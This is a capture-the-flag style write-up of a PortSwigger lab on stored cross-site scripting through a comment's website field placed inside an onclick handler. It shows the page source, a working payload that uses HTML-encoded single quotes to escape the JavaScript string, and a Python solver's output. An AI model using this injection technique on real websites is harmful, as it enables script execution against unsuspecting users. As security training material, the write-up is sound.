# Lab: Stored XSS into onclick event with angle brackets and double quotes HTML-encoded and single quotes and backslash escaped

### Instructions

This lab contains a stored cross-site scripting vulnerability in the comment functionality.

To solve this lab, submit a comment that calls the `alert` function when the comment author name is clicked. 

### Solution

Making a comment and putting the website as `http://test.com` we can see the following in the page source:

```html
<a id="author" href="http://test.com" onclick="var tracker={track(){}};tracker.track('http://test.com');">test</a> | 21 December 2026
```

Let's update this to:

```
http://test?&apos;-alert(1)-&apos;
```

Which will post the comment.

We can then click on our created comment name to trigger the alert and solve the lab.

### Python Solution

See `xss_20.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Cross-Site_Scripting/XSS_20_stored_xss_into_onclick_event_with_angle_brackets_and_double_quotes_html-encoded_and_single_quotes_and_backslash_escaped]
└─$ python xss_20.py https://0a6e00b204cb250d847ba574008200ef.web-security-academy.net/
[*] Performing stored XSS to trigger an alert
[+] Payload is: http://test?&apos;-alert(1)-&apos;
[+] Lab solved!
```